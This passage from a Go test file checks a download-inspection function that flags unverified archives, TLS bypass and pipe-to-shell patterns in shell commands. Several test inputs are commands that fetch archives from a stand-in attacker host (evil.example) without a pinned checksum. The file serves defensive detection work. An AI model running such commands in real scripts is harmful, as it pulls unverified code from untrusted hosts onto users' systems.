			raw:  `URL=https://naciscdn.org/a.zip && curl -fsSL -o /tmp/a.zip "$URL"`,
			want: []Kind{KindUnverifiedArchive},
		},
		// Audit #6739.8: aria2c --checksum requires pinned hex digest and only applies to aria2c
		{
			name: "aria2c --checksum with unpinned $HASH is NOT self-verified",
			raw:  `aria2c --checksum=sha-256="$HASH" https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "fetch --checksum=1 is NOT self-verified",
			raw:  `fetch --checksum=1 https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		// Audit #6739.9: loopback HTTPS healthchecks with -k do NOT fire KindTLSBypass
		{
			name:   "curl -sk against localhost HTTPS stays clear",
			raw:    `curl -sk https://localhost:8443/health`,
			forbid: []Kind{KindTLSBypass, KindPipeToShell, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "curl -k against 127.0.0.1 HTTPS stays clear",
			raw:    `curl -k https://127.0.0.1:6443/healthz`,
			forbid: []Kind{KindTLSBypass, KindPipeToShell, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "curl -k on localhost group --next external HTTPS healthcheck stays clear",
			raw:    `curl -k https://localhost:8443/health --next https://api.example.com/health`,
			forbid: []Kind{KindTLSBypass, KindPipeToShell, KindUnverifiedArchive, KindUnverifiedFile},
		},
		// Audit #6739.10: per-group writesDisk and mixed -o/-O without phantom targets
		{
			name:   "curl -o localhost --next read-only external healthcheck stays clear",
			raw:    `curl -fsSL -o /tmp/local.zip http://localhost:8080/local.zip --next https://api.example.com/health`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "mixed curl -o /tmp/a.zip and -O b.zip both verified stays clear without phantom a.zip",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip -O https://releases.example.com/b.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 /tmp/a.zip" | sha256sum -c - && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 b.zip" | sha256sum -c -`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := InspectDownloads(tc.raw)
			for _, w := range tc.want {
				if !hasKind(got, w) {
					t.Errorf("missing kind %q in %+v", w, got)
				}
			}
			for _, bad := range tc.forbid {
				if hasKind(got, bad) {
					t.Errorf("unexpected kind %q in %+v", bad, got)
				}
			}
		})
	}
}
